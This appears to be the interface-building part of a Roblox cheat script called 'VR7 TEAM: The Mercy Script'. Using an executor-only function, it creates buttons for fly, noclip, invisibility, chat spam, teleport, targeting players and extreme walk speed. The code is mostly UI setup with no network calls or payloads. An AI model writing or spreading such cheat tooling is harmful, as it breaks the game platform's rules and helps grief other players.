    local CreditsScrollingFrame = Instance.new("ScrollingFrame")
    local CreditsLabel = Instance.new("TextLabel")
    local WhoWeAreButton = Instance.new("TextButton")
    local TrollFaceImage = Instance.new("ImageLabel")
    local ServerImageLabel = Instance.new("ImageLabel")
    local AssetsFolder = Instance.new("Folder")
    local TicketAssetButton = Instance.new("ImageButton")
    local ClickAssetButton = Instance.new("ImageButton")
    local AngularVelocityEffect = Instance.new("BodyAngularVelocity")
    local FlyPadButton = Instance.new("ImageButton")
    local FlyPadGradient = Instance.new("UIGradient")
    local FlyAButton = Instance.new("TextButton")
    local FlyDButton = Instance.new("TextButton")
    local FlyWButton = Instance.new("TextButton")
    local FlySButton = Instance.new("TextButton")
    local OpenCloseButton = Instance.new("ImageButton")
    local UICornerInstance = Instance.new("UICorner")
    getgenv().Checksub_Button = Instance.new("TextButton")
    function CreateToggle(ToggleParent)
        TicketAssetButton:Clone().Parent = ToggleParent
    end
    function CreateClicker(ClickerParent)
        ClickAssetButton:Clone().Parent = ClickerParent
    end
    MainScreenGui.Name = "VR7"
    MainScreenGui.Parent = game.CoreGui
    MainScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    BackgroundImageLabel.Name = "Background"
    BackgroundImageLabel.Parent = MainScreenGui
    BackgroundImageLabel.AnchorPoint = Vector2.new(0.5, 0.5)
    BackgroundImageLabel.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    BackgroundImageLabel.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    BackgroundImageLabel.Position = UDim2.new(0, 0, - 1, 0)
    BackgroundImageLabel.Size = UDim2.new(0, 500, 0, 350)
    BackgroundImageLabel.ZIndex = 9
    BackgroundImageLabel.Image = "rbxassetid://16865804820"
    BackgroundImageLabel.ImageColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    BackgroundImageLabel.ImageTransparency = 0.6
    BackgroundImageLabel.ScaleType = Enum.ScaleType.Tile
    BackgroundImageLabel.SliceCenter = Rect.new(0, 256, 0, 256)
    BackgroundImageLabel.TileSize = UDim2.new(0, 30, 0, 30)
    BackgroundImageLabel.Active = true
    BackgroundImageLabel.Draggable = true
    BackgroundUIStroke.Color = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    BackgroundUIStroke.Thickness = 3
    BackgroundUIStroke.Parent = BackgroundImageLabel
    TitleBarLabel.Name = "TitleBarLabel"
    TitleBarLabel.Parent = BackgroundImageLabel
    TitleBarLabel.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    TitleBarLabel.BackgroundTransparency = 0.25
    TitleBarLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
    TitleBarLabel.BorderSizePixel = 0
    TitleBarLabel.Size = UDim2.new(1, 0, 0, 30)
    TitleBarLabel.Font = Enum.Font.GothamBold
    TitleBarLabel.Text = "       VR7 TEAM: The Mercy Script"
    TitleBarLabel.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    TitleBarLabel.TextScaled = true
    TitleBarLabel.TextSize = 12
    TitleBarLabel.TextWrapped = true
    TitleBarLabel.TextXAlignment = Enum.TextXAlignment.Left
    SectionList.Name = "SectionList"
    SectionList.Parent = BackgroundImageLabel
    SectionList.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    SectionList.BackgroundTransparency = 0.5
    SectionList.BorderColor3 = Color3.fromRGB(0, 0, 0)
    SectionList.BorderSizePixel = 0
    SectionList.Position = UDim2.new(0, 0, 0, 30)
    SectionList.Size = UDim2.new(0, 105, 0, 320)
    HomeSectionButton.Name = "Home_Section_Button"
    HomeSectionButton.Parent = SectionList
    HomeSectionButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    HomeSectionButton.BackgroundTransparency = 0.5
    HomeSectionButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    HomeSectionButton.BorderSizePixel = 0
    HomeSectionButton.Position = UDim2.new(0, 0, 0, 25)
    HomeSectionButton.Size = UDim2.new(0, 105, 0, 30)
    HomeSectionButton.Font = Enum.Font.Oswald
    HomeSectionButton.Text = "\239\191\189\217\132\217\130\216\167\216\166\217\133\216\169 \216\167\217\132\216\177\216\166\217\138\216\179\217\138\216\169 | Home"
    HomeSectionButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    HomeSectionButton.TextScaled = true
    HomeSectionButton.TextSize = 14
    HomeSectionButton.TextWrapped = true
    GameSectionButton.Name = "Game_Section_Button"
    GameSectionButton.Parent = SectionList
    GameSectionButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    GameSectionButton.BackgroundTransparency = 0.5
    GameSectionButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    GameSectionButton.BorderSizePixel = 0
    GameSectionButton.Position = UDim2.new(0, 0, 0, 65)
    GameSectionButton.Size = UDim2.new(0, 105, 0, 30)
    GameSectionButton.Font = Enum.Font.Oswald
    GameSectionButton.Text = "\239\191\189\217\132\216\170\216\174\216\177\217\138\216\168 | Game "
    GameSectionButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    GameSectionButton.TextScaled = true
    GameSectionButton.TextSize = 14
    GameSectionButton.TextWrapped = true
    CharacterSectionButton.Name = "Character_Section_Button"
    CharacterSectionButton.Parent = SectionList
    CharacterSectionButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    CharacterSectionButton.BackgroundTransparency = 0.5
    CharacterSectionButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    CharacterSectionButton.BorderSizePixel = 0
    CharacterSectionButton.Position = UDim2.new(0, 0, 0, 105)
    CharacterSectionButton.Size = UDim2.new(0, 105, 0, 30)
    CharacterSectionButton.Font = Enum.Font.Oswald
    CharacterSectionButton.Text = "\239\191\189\217\132\216\167\216\185\216\168 | Character"
    CharacterSectionButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    CharacterSectionButton.TextScaled = true
    CharacterSectionButton.TextSize = 14
    CharacterSectionButton.TextWrapped = true
    TargetSectionButton.Name = "Target_Section_Button"
    TargetSectionButton.Parent = SectionList
    TargetSectionButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    TargetSectionButton.BackgroundTransparency = 0.5
    TargetSectionButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    TargetSectionButton.BorderSizePixel = 0
    TargetSectionButton.Position = UDim2.new(0, 0, 0, 145)
    TargetSectionButton.Size = UDim2.new(0, 105, 0, 30)
    TargetSectionButton.Font = Enum.Font.Oswald
    TargetSectionButton.Text = " \216\167\216\179\216\170\217\135\216\175\216\167\217\129 | Target"
    TargetSectionButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    TargetSectionButton.TextScaled = true
    TargetSectionButton.TextSize = 14
    TargetSectionButton.TextWrapped = true
    AnimationsSectionButton.Name = "Animations_Section_Button"
    AnimationsSectionButton.Parent = SectionList
    AnimationsSectionButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AnimationsSectionButton.BackgroundTransparency = 0.5
    AnimationsSectionButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AnimationsSectionButton.BorderSizePixel = 0
    AnimationsSectionButton.Position = UDim2.new(0, 0, 0, 185)
    AnimationsSectionButton.Size = UDim2.new(0, 105, 0, 30)
    AnimationsSectionButton.Font = Enum.Font.Oswald
    AnimationsSectionButton.Text = "\239\191\189\217\134\217\133\217\138\216\180\217\134\216\167\216\170 | Anims"
    AnimationsSectionButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    AnimationsSectionButton.TextScaled = true
    AnimationsSectionButton.TextSize = 14
    AnimationsSectionButton.TextWrapped = true
    MiscSectionButton.Name = "Misc_Section_Button"
    MiscSectionButton.Parent = SectionList
    MiscSectionButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    MiscSectionButton.BackgroundTransparency = 0.5
    MiscSectionButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    MiscSectionButton.BorderSizePixel = 0
    MiscSectionButton.Position = UDim2.new(0, 0, 0, 225)
    MiscSectionButton.Size = UDim2.new(0, 105, 0, 30)
    MiscSectionButton.Font = Enum.Font.Oswald
    MiscSectionButton.Text = "\239\191\189\216\174\216\177\217\137 | Misc"
    MiscSectionButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    MiscSectionButton.TextScaled = true
    MiscSectionButton.TextSize = 14
    MiscSectionButton.TextWrapped = true
    CreditsSectionButton.Name = "Credits_Section_Button"
    CreditsSectionButton.Parent = SectionList
    CreditsSectionButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    CreditsSectionButton.BackgroundTransparency = 0.5
    CreditsSectionButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    CreditsSectionButton.BorderSizePixel = 0
    CreditsSectionButton.Position = UDim2.new(0, 0, 0, 265)
    CreditsSectionButton.Size = UDim2.new(0, 105, 0, 30)
    CreditsSectionButton.Font = Enum.Font.Oswald
    CreditsSectionButton.Text = "\239\191\189\217\132\216\173\217\130\217\136\217\130 | Credits"
    CreditsSectionButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    CreditsSectionButton.TextScaled = true
    CreditsSectionButton.TextSize = 14
    CreditsSectionButton.TextWrapped = true
    GameSectionFrame.Name = "Game_Section"
    GameSectionFrame.Parent = BackgroundImageLabel
    GameSectionFrame.Active = true
    GameSectionFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    GameSectionFrame.BackgroundTransparency = 1
    GameSectionFrame.BorderColor3 = Color3.fromRGB(0, 0, 0)
    GameSectionFrame.BorderSizePixel = 0
    GameSectionFrame.Position = UDim2.new(0, 105, 0, 30)
    GameSectionFrame.Size = UDim2.new(0, 395, 0, 320)
    GameSectionFrame.Visible = false
    GameSectionFrame.CanvasSize = UDim2.new(0, 0, 1.1, 0)
    GameSectionFrame.ScrollBarThickness = 5
    ChatMissingButton.Name = "ChatMissing_Button"
    ChatMissingButton.Parent = GameSectionFrame
    ChatMissingButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ChatMissingButton.BackgroundTransparency = 0.5
    ChatMissingButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ChatMissingButton.BorderSizePixel = 0
    ChatMissingButton.Position = UDim2.new(0, 210, 0, 125)
    ChatMissingButton.Size = UDim2.new(0, 150, 0, 30)
    ChatMissingButton.Font = Enum.Font.Oswald
    ChatMissingButton.Text = "\239\191\189\216\185\217\132\217\138\217\130 \216\167\217\132\216\180\216\167\216\170"
    ChatMissingButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ChatMissingButton.TextScaled = true
    ChatMissingButton.TextSize = 14
    ChatMissingButton.TextWrapped = true
    getgenv().Checksub_Button.Name = "Checksub_Button"
    getgenv().Checksub_Button.Parent = HomeSection
    getgenv().Checksub_Button.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().Checksub_Button.BackgroundTransparency = 0.5
    getgenv().Checksub_Button.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().Checksub_Button.BorderSizePixel = 2
    getgenv().Checksub_Button.Position = UDim2.new(0, 130, 0, 25)
    getgenv().Checksub_Button.Size = UDim2.new(0, 20, 0, 20)
    getgenv().Checksub_Button.Font = Enum.Font.Oswald
    getgenv().Checksub_Button.Text = "?"
    getgenv().Checksub_Button.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().Checksub_Button.TextScaled = true
    getgenv().Checksub_Button.TextSize = 14
    getgenv().Checksub_Button.TextWrapped = true
    JerkingButton.Name = "Jerking_Button"
    JerkingButton.Parent = GameSectionFrame
    JerkingButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    JerkingButton.BackgroundTransparency = 0.5
    JerkingButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    JerkingButton.BorderSizePixel = 0
    JerkingButton.Position = UDim2.new(0, 210, 0, 175)
    JerkingButton.Size = UDim2.new(0, 150, 0, 30)
    JerkingButton.Font = Enum.Font.Oswald
    JerkingButton.Text = "\239\191\189\217\132\216\185\216\167\216\175\216\169 \216\167\217\132\216\179\216\177\217\138\216\169"
    JerkingButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    JerkingButton.TextScaled = true
    JerkingButton.TextSize = 14
    JerkingButton.TextWrapped = true
    SpamButton.Name = "Spam Button"
    SpamButton.Parent = GameSectionFrame
    SpamButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    SpamButton.BackgroundTransparency = 0.5
    SpamButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    SpamButton.BorderSizePixel = 0
    SpamButton.Position = UDim2.new(0, 25, 0, 125)
    SpamButton.Size = UDim2.new(0, 150, 0, 30)
    SpamButton.Font = Enum.Font.Oswald
    SpamButton.Text = "\239\191\189\217\129\216\185\217\138\217\132 \216\179\216\168\216\167\217\133"
    SpamButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    SpamButton.TextScaled = true
    SpamButton.TextSize = 14
    SpamButton.TextWrapped = true
    CommandInput.Name = "CMDBar"
    CommandInput.Parent = GameSectionFrame
    CommandInput.AnchorPoint = Vector2.new(0.5, 0.5)
    CommandInput.BackgroundColor3 = Color3.fromRGB(SecondaryRed, SecondaryGreen, SecondaryBlue)
    CommandInput.BackgroundTransparency = 0.3
    CommandInput.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    CommandInput.Position = UDim2.new(0.5, 0, 0, 45)
    CommandInput.Size = UDim2.new(0, 275, 0, 40)
    CommandInput.Font = Enum.Font.Gotham
    CommandInput.PlaceholderColor3 = Color3.fromRGB(0, 0, 0)
    CommandInput.PlaceholderText = "[Cmdbar] \216\174\216\167\217\134\216\169 \216\167\217\132\216\167\217\136\216\167\217\133\216\177"
    CommandInput.Text = ""
    CommandInput.TextColor3 = Color3.fromRGB(20, 20, 20)
    CommandInput.TextSize = 16
    CommandInput.TextWrapped = true
    ChatBar.Name = "ChatBar"
    ChatBar.Parent = GameSectionFrame
    ChatBar.AnchorPoint = Vector2.new(0.5, 0.5)
    ChatBar.BackgroundColor3 = Color3.fromRGB(SecondaryRed, SecondaryGreen, SecondaryBlue)
    ChatBar.BackgroundTransparency = 0.3
    ChatBar.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ChatBar.Position = UDim2.new(0.5, 0, 0, 90)
    ChatBar.Size = UDim2.new(0, 275, 0, 40)
    ChatBar.Font = Enum.Font.Gotham
    ChatBar.PlaceholderColor3 = Color3.fromRGB(0, 0, 0)
    ChatBar.PlaceholderText = "\239\191\189\217\132\216\167\217\133"
    ChatBar.Text = ""
    ChatBar.TextColor3 = Color3.fromRGB(20, 20, 20)
    ChatBar.TextSize = 18
    ChatBar.TextWrapped = true
    HomeSection.Name = "Home_Section"
    HomeSection.Parent = BackgroundImageLabel
    HomeSection.Active = true
    HomeSection.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    HomeSection.BackgroundTransparency = 1
    HomeSection.BorderColor3 = Color3.fromRGB(0, 0, 0)
    HomeSection.BorderSizePixel = 0
    HomeSection.Position = UDim2.new(0, 105, 0, 30)
    HomeSection.Size = UDim2.new(0, 395, 0, 320)
    HomeSection.CanvasSize = UDim2.new(0, 0, 0, 0)
    HomeSection.ScrollBarThickness = 5
    ProfileImage.Name = "Profile_Image"
    ProfileImage.Parent = HomeSection
    ProfileImage.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    ProfileImage.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ProfileImage.BorderSizePixel = 0
    ProfileImage.Position = UDim2.new(0, 25, 0, 25)
    ProfileImage.Size = UDim2.new(0, 100, 0, 100)
    ProfileImage.Image = PlayersService:GetUserThumbnailAsync(LocalPlayer.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.HeadshotThumbnailSize)
    UIStrokeInstance.Color = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    UIStrokeInstance.Thickness = 1
    UIStrokeInstance.Parent = ProfileImage
    WelcomeLabel.Name = "Welcome_Label"
    WelcomeLabel.Parent = HomeSection
    WelcomeLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    WelcomeLabel.BackgroundTransparency = 1
    WelcomeLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
    WelcomeLabel.BorderSizePixel = 0
    WelcomeLabel.Position = UDim2.new(0, 174, 0, 25)
    WelcomeLabel.Size = UDim2.new(0, 200, 0, 100)
    WelcomeLabel.Font = Enum.Font.SourceSans
    if WhatTime() ~= "dark" then
        WelcomeLabel.Text = "\239\191\189\216\168\216\167\216\173 \216\167\217\132\217\134\217\136\216\177 " .. LocalPlayer.DisplayName .. "@\n\216\167\216\182\216\186\216\183 [B] \217\132\216\167\216\174\217\129\216\167\216\161 \216\167\217\132\217\136\216\167\216\172\217\135\216\169"
    else
        WelcomeLabel.Text = "\239\191\189\216\179\216\167\216\161 \216\167\217\132\217\134\217\136\216\177 " .. LocalPlayer.DisplayName .. "@\n\216\167\216\182\216\186\216\183 [B] \217\132\216\167\216\174\217\129\216\167\216\161 \216\167\217\132\217\136\216\167\216\172\217\135\216\169"
    end
    WelcomeLabel.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    WelcomeLabel.TextSize = 24
    WelcomeLabel.TextWrapped = true
    WelcomeLabel.TextXAlignment = Enum.TextXAlignment.Right
    WelcomeLabel.TextYAlignment = Enum.TextYAlignment.Top
    AnnounceLabelFrame.Name = "Announce_Label_Frame"
    AnnounceLabelFrame.Parent = HomeSection
    AnnounceLabelFrame.Size = UDim2.new(0, 350, 0, 150)
    AnnounceLabelFrame.Position = UDim2.new(0, 25, 0, 150)
    AnnounceLabelFrame.BackgroundTransparency = 1
    local AnnounceTrailClone = UIStrokeInstance:Clone()
    AnnounceTrailClone.Color = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AnnounceTrailClone.Parent = AnnounceLabelFrame
    AnnounceLabel.Name = "Announce_Label"
    AnnounceLabel.Parent = AnnounceLabelFrame
    AnnounceLabel.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    AnnounceLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AnnounceLabel.BorderSizePixel = 0
    AnnounceLabel.Size = UDim2.new(0, 350, 0, 150)
    AnnounceLabel.Font = Enum.Font.SourceSans
    AnnounceLabel.Text = "\239\191\189\217\133\217\138\216\185 \216\167\217\132\216\173\217\130\217\136\217\130 \217\133\216\173\217\129\217\136\216\184\216\169 \217\132\216\179\217\138\216\177\217\129\216\177 VR7\n\216\167\217\132\217\133\216\183\217\136\216\177\217\138\217\134 \216\186\217\138\216\177 \217\133\216\179\216\164\217\136\217\132\217\138\217\134 \216\185\217\134 \216\179\217\136\216\161 \216\167\217\132\216\167\216\179\216\170\216\174\216\175\216\167\217\133.\n\n\217\134\216\170\217\133\217\134\217\137 \216\167\217\134 \217\138\216\185\216\172\216\168\217\131 \216\167\217\132\216\179\217\131\216\177\216\168\216\170."
    AnnounceLabel.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AnnounceLabel.TextSize = 24
    AnnounceLabel.TextWrapped = true
    AnnounceLabel.TextXAlignment = Enum.TextXAlignment.Right
    AnnounceLabel.TextYAlignment = Enum.TextYAlignment.Top
    CharacterSectionFrame.Name = "Character_Section"
    CharacterSectionFrame.Parent = BackgroundImageLabel
    CharacterSectionFrame.Active = true
    CharacterSectionFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    CharacterSectionFrame.BackgroundTransparency = 1
    CharacterSectionFrame.BorderColor3 = Color3.fromRGB(0, 0, 0)
    CharacterSectionFrame.BorderSizePixel = 0
    CharacterSectionFrame.Position = UDim2.new(0, 105, 0, 30)
    CharacterSectionFrame.Size = UDim2.new(0, 395, 0, 320)
    CharacterSectionFrame.Visible = false
    CharacterSectionFrame.CanvasSize = UDim2.new(0, 0, 1.1, 0)
    CharacterSectionFrame.ScrollBarThickness = 5
    WalkSpeedButton.Name = "WalkSpeed_Button"
    WalkSpeedButton.Parent = CharacterSectionFrame
    WalkSpeedButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    WalkSpeedButton.BackgroundTransparency = 0.5
    WalkSpeedButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    WalkSpeedButton.BorderSizePixel = 0
    WalkSpeedButton.Position = UDim2.new(0, 25, 0, 25)
    WalkSpeedButton.Size = UDim2.new(0, 150, 0, 30)
    WalkSpeedButton.Font = Enum.Font.Oswald
    WalkSpeedButton.Text = "Ws |\216\167\217\132\216\179\216\177\216\185\217\135"
    WalkSpeedButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    WalkSpeedButton.TextScaled = true
    WalkSpeedButton.TextSize = 14
    WalkSpeedButton.TextWrapped = true
    WalkSpeedInput.Name = "WalkSpeed_Input"
    WalkSpeedInput.Parent = CharacterSectionFrame
    WalkSpeedInput.BackgroundColor3 = Color3.fromRGB(SecondaryRed, SecondaryGreen, SecondaryBlue)
    WalkSpeedInput.BackgroundTransparency = 0.3
    WalkSpeedInput.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    WalkSpeedInput.Position = UDim2.new(0, 210, 0, 25)
    WalkSpeedInput.Size = UDim2.new(0, 175, 0, 30)
    WalkSpeedInput.Font = Enum.Font.Gotham
    WalkSpeedInput.PlaceholderColor3 = Color3.fromRGB(0, 0, 0)
    if game.PlaceId ~= 11379739543 then
        WalkSpeedInput.PlaceholderText = "Number [1-99999]"
    else
        WalkSpeedInput.PlaceholderText = "Number [1-10]"
    end
    WalkSpeedInput.Text = ""
    WalkSpeedInput.TextColor3 = Color3.fromRGB(20, 20, 20)
    WalkSpeedInput.TextSize = 14
    WalkSpeedInput.TextWrapped = true
    ClearCheckpointButton.Name = "ClearCheckpoint_Button"
    ClearCheckpointButton.Parent = CharacterSectionFrame
    ClearCheckpointButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ClearCheckpointButton.BackgroundTransparency = 0.5
    ClearCheckpointButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ClearCheckpointButton.BorderSizePixel = 0
    ClearCheckpointButton.Position = UDim2.new(0, 210, 0, 225)
    ClearCheckpointButton.Size = UDim2.new(0, 150, 0, 30)
    ClearCheckpointButton.Font = Enum.Font.Oswald
    ClearCheckpointButton.Text = "\239\191\189\216\178\216\167\217\132\217\135 \216\167\217\132\216\180\217\138\217\131 \216\168\217\136\217\138\217\134\216\170"
    ClearCheckpointButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ClearCheckpointButton.TextScaled = true
    ClearCheckpointButton.TextSize = 14
    ClearCheckpointButton.TextWrapped = true
    JumpPowerInput.Name = "JumpPower_Input"
    JumpPowerInput.Parent = CharacterSectionFrame
    JumpPowerInput.BackgroundColor3 = Color3.fromRGB(SecondaryRed, SecondaryGreen, SecondaryBlue)
    JumpPowerInput.BackgroundTransparency = 0.3
    JumpPowerInput.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    JumpPowerInput.Position = UDim2.new(0, 210, 0, 75)
    JumpPowerInput.Size = UDim2.new(0, 175, 0, 30)
    JumpPowerInput.Font = Enum.Font.Gotham
    JumpPowerInput.PlaceholderColor3 = Color3.fromRGB(0, 0, 0)
    JumpPowerInput.PlaceholderText = "Number [1-99999]"
    JumpPowerInput.Text = ""
    JumpPowerInput.TextColor3 = Color3.fromRGB(20, 20, 20)
    JumpPowerInput.TextSize = 14
    JumpPowerInput.TextWrapped = true
    JumpPowerButton.Name = "JumpPower_Button"
    JumpPowerButton.Parent = CharacterSectionFrame
    JumpPowerButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    JumpPowerButton.BackgroundTransparency = 0.5
    JumpPowerButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    JumpPowerButton.BorderSizePixel = 0
    JumpPowerButton.Position = UDim2.new(0, 25, 0, 75)
    JumpPowerButton.Size = UDim2.new(0, 150, 0, 30)
    JumpPowerButton.Font = Enum.Font.Oswald
    JumpPowerButton.Text = "\239\191\189\217\132\217\134\216\183 | Jump"
    JumpPowerButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    JumpPowerButton.TextScaled = true
    JumpPowerButton.TextSize = 14
    JumpPowerButton.TextWrapped = true
    SaveCheckpointButton.Name = "SaveCheckpoint_Button"
    SaveCheckpointButton.Parent = CharacterSectionFrame
    SaveCheckpointButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    SaveCheckpointButton.BackgroundTransparency = 0.5
    SaveCheckpointButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    SaveCheckpointButton.BorderSizePixel = 0
    SaveCheckpointButton.Position = UDim2.new(0, 210, 0, 175)
    SaveCheckpointButton.Size = UDim2.new(0, 150, 0, 30)
    SaveCheckpointButton.Font = Enum.Font.Oswald
    SaveCheckpointButton.Text = "\239\191\189\217\129\216\184 \216\167\217\132\216\180\217\138\217\131 \216\168\217\136\217\138\217\134\216\170"
    SaveCheckpointButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    SaveCheckpointButton.TextScaled = true
    SaveCheckpointButton.TextSize = 14
    SaveCheckpointButton.TextWrapped = true
    NoclipButton.Name = "Noclip_Button"
    NoclipButton.Parent = CharacterSectionFrame
    NoclipButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    NoclipButton.BackgroundTransparency = 0.5
    NoclipButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    NoclipButton.BorderSizePixel = 0
    NoclipButton.Position = UDim2.new(0, 25, 0, 225)
    NoclipButton.Size = UDim2.new(0, 150, 0, 30)
    NoclipButton.Font = Enum.Font.Oswald
    NoclipButton.Text = "\239\191\189\217\136\217\131\217\132\217\138\216\168"
    NoclipButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    NoclipButton.TextScaled = true
    NoclipButton.TextSize = 14
    NoclipButton.TextWrapped = true
    InvisibleButton.Name = "Invisible_Button"
    InvisibleButton.Parent = CharacterSectionFrame
    InvisibleButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    InvisibleButton.BackgroundTransparency = 0.5
    InvisibleButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    InvisibleButton.BorderSizePixel = 0
    InvisibleButton.Position = UDim2.new(0, 25, 0, 275)
    InvisibleButton.Size = UDim2.new(0, 150, 0, 30)
    InvisibleButton.Font = Enum.Font.Oswald
    InvisibleButton.Text = "\239\191\189\216\174\216\170\217\129\216\167\216\161"
    InvisibleButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    InvisibleButton.TextScaled = true
    InvisibleButton.TextSize = 14
    InvisibleButton.TextWrapped = true
    ShiftLockButton.Name = "ShiftLock_Button"
    ShiftLockButton.Parent = CharacterSectionFrame
    ShiftLockButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ShiftLockButton.BackgroundTransparency = 0.5
    ShiftLockButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ShiftLockButton.BorderSizePixel = 0
    ShiftLockButton.Position = UDim2.new(0, 25, 0, 325)
    ShiftLockButton.Size = UDim2.new(0, 150, 0, 30)
    ShiftLockButton.Font = Enum.Font.Oswald
    ShiftLockButton.Text = "\239\191\189\217\129\217\132 \216\167\217\132\217\131\216\167\217\133\217\138\216\177\216\167"
    ShiftLockButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ShiftLockButton.TextScaled = true
    ShiftLockButton.TextSize = 14
    ShiftLockButton.TextWrapped = true
    RespawnButton.Name = "Respawn_Button"
    RespawnButton.Parent = CharacterSectionFrame
    RespawnButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    RespawnButton.BackgroundTransparency = 0.5
    RespawnButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    RespawnButton.BorderSizePixel = 0
    RespawnButton.Position = UDim2.new(0, 210, 0, 325)
    RespawnButton.Size = UDim2.new(0, 150, 0, 30)
    RespawnButton.Font = Enum.Font.Oswald
    RespawnButton.Text = "\239\191\189\217\138\216\179\216\168\217\136\217\134"
    RespawnButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    RespawnButton.TextScaled = true
    RespawnButton.TextSize = 14
    RespawnButton.TextWrapped = true
    TeleportToolButton.Name = "TeleportTool_Button"
    TeleportToolButton.Parent = CharacterSectionFrame
    TeleportToolButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    TeleportToolButton.BackgroundTransparency = 0.5
    TeleportToolButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    TeleportToolButton.BorderSizePixel = 0
    TeleportToolButton.Position = UDim2.new(0, 210, 0, 275)
    TeleportToolButton.Size = UDim2.new(0, 150, 0, 30)
    TeleportToolButton.Font = Enum.Font.Oswald
    TeleportToolButton.Text = "\239\191\189\216\175\216\167\216\169 \216\167\217\132\216\167\217\134\216\170\217\130\216\167\217\132"
    TeleportToolButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    TeleportToolButton.TextScaled = true
    TeleportToolButton.TextSize = 14
    TeleportToolButton.TextWrapped = true
